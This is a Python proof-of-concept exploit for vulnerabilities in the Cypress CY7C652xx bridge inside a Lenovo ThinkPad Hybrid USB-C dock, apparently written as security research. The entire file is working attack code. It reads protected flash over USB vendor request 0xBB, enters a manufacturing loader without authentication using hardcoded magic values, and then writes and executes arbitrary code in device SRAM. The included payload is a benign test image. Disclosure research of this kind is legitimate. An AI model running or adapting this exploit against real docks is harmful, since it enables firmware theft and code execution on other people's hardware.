#!/usr/bin/env python3
"""Single-file proof of concept for the CY7C652xx findings.

Runs three stages against a connected ThinkPad Hybrid USB-C with USB-A Dock.
Each stage inspects the live USB topology first and is skipped when its result
is already present, so the script is safe to re-run and can be resumed after an
interruption without repeating work.

  stage 1   read the protected 0x0000..0x21FF flash region  (0xBB)
            skipped when the dump file already exists
  stage 2   unauthenticated switch to the manufacturing loader (0xBE)
            skipped when 04b4:00fa (or the payload) is already present
  stage 3   write the payload to SRAM and execute it  (0xBC, 0xBF)
            skipped when the payload identity dead:beef already enumerates

Dependency: python3 -m pip install libusb1
"""
from __future__ import annotations

import argparse
import hashlib
import sys
import time
from pathlib import Path

CYPRESS_SERIAL_IDS = {(0x04B4, 0x5210), (0x04B4, 0x5218),
                      (0x04B4, 0x5219), (0x04B4, 0x521A)}
LENOVO_DOCK_IDS = {(0x17EF, 0xA354), (0x17EF, 0xA35F)}
MANUFACTURING_IDS = {(0x04B4, 0x00FA), (0x04B4, 0x20F0)}
PAYLOAD_VID, PAYLOAD_PID = 0xDEAD, 0xBEEF

VENDOR_OUT, VENDOR_IN = 0x40, 0xC0
REQ_READ_MEMORY = 0xBB
REQ_WRITE_MEMORY = 0xBC
REQ_SIGNATURE = 0xBD
REQ_MANUFACTURING = 0xBE
REQ_EXECUTE = 0xBF
MFG_VALUE, MFG_INDEX = 0xA6BC, 0xB9B2

HID_CLASS = 0x03
HID_SET_REPORT_REQUEST_TYPE = 0x21
HID_SET_REPORT = 0x09
HID_OUTPUT_REPORT_VALUE = 0x02EE
ENTER_UPDATE_REPORT = bytes.fromhex("ee bc a6 b2 b9")

RAM_FIRST, RAM_LIMIT = 0x20000760, 0x20000FA0
RAM_ENTRY = 0x20000761
WRITE_CHUNK = 2016
EXPECTED_MANUFACTURER = "POC"
EXPECTED_PRODUCT = "POC"

PROTECTED_FIRST, PROTECTED_LENGTH = 0x0000, 0x2200
READ_CHUNK = 64


def emit(stage: str, status: str, detail: str = "") -> None:
    print(f"{status:<7} {stage}: {detail}")


class USBDevice:
    def __init__(self, handle, interface: int | None):
        self.handle = handle
        self.interface = interface

    def close(self) -> None:
        if self.handle is None:
            return
        if self.interface is not None:
            try:
                self.handle.releaseInterface(self.interface)
            except Exception:
                pass
        self.handle.close()
        self.handle = None


class USBHost:
    """Minimal direct-libusb discovery and vendor transport."""

    def __init__(self):
        try:
            import usb1
        except ImportError as exc:
            raise RuntimeError(
                "missing USB backend: python3 -m pip install libusb1") from exc
        self.usb1 = usb1
        self.context = usb1.USBContext()
        self.context.open()

    def close(self) -> None:
        if self.context is not None:
            self.context.close()
            self.context = None

    def __enter__(self) -> "USBHost":
        return self

    def __exit__(self, *_: object) -> None:
        self.close()

    def present(self) -> set[tuple[int, int]]:
        """Every VID/PID currently enumerated."""
        found = set()
        for device in self.context.getDeviceIterator(skip_on_error=True):
            found.add((device.getVendorID(), device.getProductID()))
        return found

    def raw(self, vid: int, pid: int):
        matches = [device for device in self.context.getDeviceIterator(skip_on_error=True)
                   if (device.getVendorID(), device.getProductID()) == (vid, pid)]
        if len(matches) != 1:
            raise RuntimeError(
                f"expected exactly one {vid:04x}:{pid:04x} device, found {len(matches)}")
        return matches[0]

    def open(self, vid: int, pid: int, interface: int | None = 0) -> USBDevice:
        device = self.raw(vid, pid)
        try:
            handle = device.open()
        except self.usb1.USBErrorAccess as exc:
            raise RuntimeError(
                "USB access denied - run as root"
            ) from exc
        try:
            if interface is not None:
                handle.claimInterface(interface)
        except Exception:
            handle.close()
            raise
        return USBDevice(handle, interface)

    def wait_open(self, vid: int, pid: int, seconds: float,
                  interface: int | None = 0) -> USBDevice | None:
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            try:
                return self.open(vid, pid, interface)
            except Exception:
                pass
            time.sleep(0.1)
        return None

    def wait_present(self, identities: set[tuple[int, int]],
                     seconds: float) -> tuple[int, int] | None:
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            found = self.present() & identities
            if found:
                return sorted(found)[0]
            time.sleep(0.1)
        return None


def normal_identity(present: set[tuple[int, int]]) -> tuple[int, int] | None:
    """The dock's normal (pre-exploit) identity, if it is still enumerated."""
    candidates = sorted(present & (CYPRESS_SERIAL_IDS | LENOVO_DOCK_IDS))
    return candidates[0] if candidates else None


def stage_read_protected(host: USBHost, output: Path, force: bool) -> bool:
    stage = "stage1_read_protected_flash"
    if output.exists() and output.stat().st_size == PROTECTED_LENGTH and not force:
        digest = hashlib.sha256(output.read_bytes()).hexdigest()
        emit(stage, "SKIP", f"{output} already holds {PROTECTED_LENGTH} bytes "
                            f"(sha256 {digest[:16]}...); pass --force to re-read")
        return True

    identity = normal_identity(host.present())
    if identity is None:
        emit(stage, "SKIP", "no normal 04b4:5218 / 17ef:a35x identity is present; "
                            "power-cycle the dock and re-run to capture this")
        return True
    vid, pid = identity

    try:
        device = host.open(vid, pid, interface=None)
    except Exception as exc:
        emit(stage, "BLOCKED", str(exc))
        return False

    collected = bytearray()
    try:
        while len(collected) < PROTECTED_LENGTH:
            target = PROTECTED_FIRST + len(collected)
            size = min(READ_CHUNK, PROTECTED_LENGTH - len(collected))
            data = bytes(device.handle.controlRead(
                VENDOR_IN, REQ_READ_MEMORY, target >> 16, target & 0xFFFF,
                size, timeout=5000))
            if not data:
                raise IOError(f"empty read at {target:#010x}")
            collected += data
    except Exception as exc:
        emit(stage, "BLOCKED", f"0xBB read failed at offset {len(collected):#x}: {exc}")
        return False
    finally:
        device.close()

    output.write_bytes(bytes(collected))
    digest = hashlib.sha256(bytes(collected)).hexdigest()
    emit(stage, "PASS", f"read {len(collected)} bytes from {PROTECTED_FIRST:#010x} via "
                        f"0xBB on {vid:04x}:{pid:04x} -> {output}")
    print(f"        sha256 {digest}")
    print(f"        initial stack pointer {int.from_bytes(collected[0:4], 'little'):#010x}"
          f"  reset vector {int.from_bytes(collected[4:8], 'little'):#010x}")
    marker = collected.find(b"CYBL")
    if marker >= 0:
        print(f"        protected CYBL boot record at {marker:#06x}")
    return True


def sole_hid_interface(device) -> int:
    numbers = {iface[0].getNumber()
               for iface in device[0] if iface[0].getClass() == HID_CLASS}
    if len(numbers) != 1:
        raise RuntimeError(f"expected exactly one HID interface, found {len(numbers)}")
    return next(iter(numbers))


def stage_enter_manufacturing(host: USBHost, wait: float, force: bool) -> bool:
    stage = "stage2_enter_manufacturing"
    present = host.present()

    if (PAYLOAD_VID, PAYLOAD_PID) in present and not force:
        emit(stage, "SKIP", "the payload is already running; the mode switch was "
                            "performed on an earlier run")
        return True
    if present & MANUFACTURING_IDS and not force:
        rendered = ", ".join(f"{v:04x}:{p:04x}" for v, p in sorted(present & MANUFACTURING_IDS))
        emit(stage, "SKIP", f"manufacturing loader already present as {rendered}")
        return True

    identity = normal_identity(present)
    if identity is None:
        emit(stage, "BLOCKED", "no dock identity found (expected 04b4:5218 or 17ef:a35x)")
        return False
    vid, pid = identity

    try:
        raw = host.raw(vid, pid)
        use_vendor = (vid, pid) in CYPRESS_SERIAL_IDS
        interface = None if use_vendor else sole_hid_interface(raw)
        device = host.open(vid, pid, interface=interface)
    except Exception as exc:
        emit(stage, "BLOCKED", str(exc))
        return False

    if use_vendor:
        print(f"        {vid:04x}:{pid:04x} vendor OUT bRequest=0xbe "
              f"wValue=0xa6bc wIndex=0xb9b2 wLength=0")
    else:
        print(f"        {vid:04x}:{pid:04x} HID SET_REPORT interface={interface} "
              f"report=0xee payload={ENTER_UPDATE_REPORT.hex(' ')}")

    try:
        try:
            if use_vendor:
                device.handle.controlWrite(VENDOR_OUT, REQ_MANUFACTURING,
                                           MFG_VALUE, MFG_INDEX, b"", timeout=5000)
            else:
                device.handle.controlWrite(HID_SET_REPORT_REQUEST_TYPE, HID_SET_REPORT,
                                           HID_OUTPUT_REPORT_VALUE, interface,
                                           ENTER_UPDATE_REPORT, timeout=5000)
        except Exception as exc:
            if exc.__class__.__name__ != "USBErrorNoDevice":
                raise
    except Exception as exc:
        emit(stage, "BLOCKED", f"0xBE request failed: {exc}")
        return False
    finally:
        device.close()

    appeared = host.wait_present(MANUFACTURING_IDS, wait)
    if appeared is None:
        emit(stage, "BLOCKED", "0xBE was accepted but no manufacturing identity appeared")
        return False
    emit(stage, "PASS", f"manufacturing loader present as "
                        f"{appeared[0]:04x}:{appeared[1]:04x}; 0xBC and 0xBF now reachable")
    return True


def write_memory_chunked(device: USBDevice, address: int, payload: bytes) -> int:
    total = 0
    for offset in range(0, len(payload), WRITE_CHUNK):
        chunk = payload[offset:offset + WRITE_CHUNK]
        target = address + offset
        try:
            written = device.handle.controlWrite(
                VENDOR_OUT, REQ_WRITE_MEMORY, target >> 16, target & 0xFFFF,
                chunk, timeout=10000)
        except Exception as exc:
            raise IOError(f"0xBC chunk at {target:#010x} "
                          f"({len(chunk)} bytes) failed: {exc}") from exc
        if written != len(chunk):
            raise IOError(f"short 0xBC chunk at {target:#010x}: {written}/{len(chunk)}")
        total += written
    return total


def read_usb_string(device: USBDevice, index: int, language: int = 0x0409,
                    attempts: int = 5) -> str:
    last_raw, last_error = b"", None
    for attempt in range(attempts):
        try:
            raw = bytes(device.handle.controlRead(
                0x80, 6, 0x0300 | index, language, 255, timeout=3000))
            last_raw = raw
            if (len(raw) >= 2 and raw[1] == 3 and raw[0] == len(raw)
                    and not (len(raw) & 1)):
                return raw[2:].decode("utf-16le")
            last_error = ValueError(
                f"descriptor advertises {raw[0] if raw else 0} bytes, returned {len(raw)}")
        except Exception as exc:
            last_error = exc
        if attempt + 1 < attempts:
            time.sleep(0.05)
    raise ValueError(f"malformed USB string {index} after {attempts} attempts: "
                     f"{last_raw.hex()}; last error: {last_error}")


def observe_hid(device: USBDevice, seconds: float) -> tuple[bool, list[str], int]:
    pressed = released = False
    packets: list[str] = []
    io_errors = 0
    try:
        device.handle.setAutoDetachKernelDriver(True)
    except Exception:
        pass
    device.handle.claimInterface(0)
    try:
        deadline = time.monotonic() + max(seconds, 3.0)
        while time.monotonic() < deadline and not (pressed and released):
            try:
                packet = bytes(device.handle.interruptRead(0x81, 8, timeout=500))
            except Exception as exc:
                name = exc.__class__.__name__
                if name in ("USBErrorTimeout", "USBErrorInterrupted"):
                    continue
                if name == "USBErrorIO" and io_errors < 8:
                    io_errors += 1
                    time.sleep(0.05)
                    continue
                raise
            packets.append(packet.hex())
            if len(packet) == 8 and packet[2] != 0:
                pressed = True
            elif pressed and packet == b"\0" * 8:
                released = True
    finally:
        try:
            device.handle.releaseInterface(0)
        except Exception:
            pass
    return pressed and released, packets[-8:], io_errors


def stage_load_and_execute(host: USBHost, payload: bytes, entry: int, wait: float, force: bool) -> bool:
    stage = "stage3_write_and_execute"

    if (PAYLOAD_VID, PAYLOAD_PID) in host.present() and not force:
        emit(stage, "SKIP", f"{PAYLOAD_VID:04x}:{PAYLOAD_PID:04x} is already enumerated; "
                            "the payload is running from a previous execution")
        return validate_payload(host, wait)

    boot = host.wait_open(0x04B4, 0x00FA, wait)
    if boot is None:
        emit(stage, "BLOCKED", "04b4:00fa is not available; stage 2 must succeed first")
        return False

    padded = payload + b"\0" * ((-len(payload)) % 8)
    try:
        try:
            written = write_memory_chunked(boot, RAM_FIRST, padded)
        except Exception as first_exc:
            boot.close()
            boot = host.wait_open(0x04B4, 0x00FA, wait)
            if boot is None:
                emit(stage, "BLOCKED", f"04b4:00fa did not reopen after a write "
                                       f"failure: {first_exc}")
                return False
            written = write_memory_chunked(boot, RAM_FIRST, padded)
        if written != len(padded):
            raise IOError(f"short write {written}/{len(padded)}")
        emit(stage, "PASS", f"0xBC wrote {written} volatile bytes to "
                            f"{RAM_FIRST:#010x}..{RAM_FIRST + written - 1:#010x}")
        try:
            boot.handle.controlWrite(VENDOR_OUT, REQ_EXECUTE, entry >> 16,
                                     entry & 0xFFFF, b"", timeout=3000)
        except Exception as exc:
            if exc.__class__.__name__ != "USBErrorNoDevice":
                raise
        emit("stage3_execute", "PASS", f"0xBF transferred control to {entry:#010x}")
    except Exception as exc:
        emit(stage, "BLOCKED", str(exc))
        return False
    finally:
        if boot is not None:
            boot.close()

    return validate_payload(host, wait)


def validate_payload(host: USBHost, wait: float) -> bool:
    app = host.wait_open(PAYLOAD_VID, PAYLOAD_PID, wait, interface=None)
    if app is None:
        recovered = host.wait_open(0x04B4, 0x00FA, wait)
        if recovered is not None:
            recovered.close()
            note = "automatic return to 04b4:00fa observed"
        else:
            note = "no automatic recovery; power-cycle required"
        emit("stage3_payload_enumeration", "BLOCKED",
             f"{PAYLOAD_VID:04x}:{PAYLOAD_PID:04x} absent; {note}")
        return False
    emit("stage3_payload_enumeration", "PASS",
         f"volatile {PAYLOAD_VID:04x}:{PAYLOAD_PID:04x} enumerated")

    ok = True
    try:
        manufacturer = read_usb_string(app, 1)
        product = read_usb_string(app, 2)
        if manufacturer != EXPECTED_MANUFACTURER or product != EXPECTED_PRODUCT:
            emit("stage3_identity", "BLOCKED", f"received {manufacturer!r} / {product!r}")
            return False
        emit("stage3_identity", "PASS",
             f"USB identity is {manufacturer!r} / {product!r}")

        signature = bytes(app.handle.controlRead(
            VENDOR_IN, REQ_SIGNATURE, 0, 0, 4, timeout=3000))
        if signature != b"CYUS":
            emit("stage3_vendor_dispatch", "BLOCKED", f"0xBD returned {signature.hex()}")
            return False
        emit("stage3_vendor_dispatch", "PASS", "0xBD returned CYUS")

        try:
            app.handle.controlWrite(VENDOR_OUT, REQ_MANUFACTURING, MFG_VALUE,
                                    MFG_INDEX, b"", timeout=3000)
        except Exception as exc:
            if exc.__class__.__name__ != "USBErrorNoDevice":
                raise
    finally:
        app.close()

    recovered = host.wait_open(0x04B4, 0x00FA, wait)
    if recovered is None:
        emit("stage3_recovery", "BLOCKED",
             "0xBE did not restore 04b4:00fa; power-cycle the dock")
        return False
    recovered.close()
    emit("stage3_recovery", "PASS", "resident 04b4:00fa returned")
    return ok


def main() -> int:
    parser = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--binary", type=Path,
                        default=Path(__file__).with_name("firmware") / "build" / "payload.bin",
                        help="payload built by ./build.sh")
    parser.add_argument("--entry", type=lambda v: int(v, 0), default=RAM_ENTRY,
                        help="Thumb entry address (default: 0x20000761)")
    parser.add_argument("--dump", type=Path,
                        default=Path(__file__).with_name("cyus-bootloader.bin"),
                        help="where stage 1 writes the protected region")
    parser.add_argument("--wait", type=float, default=8.0)
    parser.add_argument("--force", action="store_true",
                        help="run every stage even if its result is already present")
    parser.add_argument("--stages", default="1,2,3",
                        help="comma-separated subset of stages to run (default: 1,2,3)")
    args = parser.parse_args()

    try:
        selected = {int(part) for part in args.stages.split(",") if part.strip()}
    except ValueError:
        print("error: --stages takes a comma-separated list such as 1,3", file=sys.stderr)
        return 2
    if not selected <= {1, 2, 3}:
        print("error: valid stages are 1, 2 and 3", file=sys.stderr)
        return 2

    payload = b""
    if selected & {3}:
        if not args.binary.is_file():
            print(f"error: payload {args.binary} not found -- run ./build.sh first",
                  file=sys.stderr)
            return 2
        payload = args.binary.read_bytes()
        padded_length = len(payload) + ((-len(payload)) % 8)
        if not payload or RAM_FIRST + padded_length > RAM_LIMIT:
            print(f"error: payload is empty or exceeds "
                  f"{RAM_FIRST:#x}..{RAM_LIMIT - 1:#x}", file=sys.stderr)
            return 2
        if not (RAM_FIRST <= (args.entry & ~1) < RAM_LIMIT):
            print(f"error: entry {args.entry:#x} is outside the fixed SRAM window",
                  file=sys.stderr)
            return 2

    try:
        host_context = USBHost()
    except RuntimeError as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2

    ok = True
    with host_context as host:
        print(f"enumerated now: "
              f"{', '.join(f'{v:04x}:{p:04x}' for v, p in sorted(host.present()))}")
        print()
        if 1 in selected:
            ok &= stage_read_protected(host, args.dump, args.force)
        if 2 in selected:
            ok &= stage_enter_manufacturing(host, args.wait, args.force)
        if 3 in selected:
            ok &= stage_load_and_execute(host, payload, args.entry, args.wait, args.force)

    print()
    print("done -- power-cycle the dock to discard all volatile state"
          if ok else "done with blocked stages -- see the output above")
    return 0 if ok else 1


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except KeyboardInterrupt:
        print("\ninterrupted", file=sys.stderr)
        raise SystemExit(130)
    except Exception as exc:
        print(f"error: {exc}", file=sys.stderr)
        raise SystemExit(2)
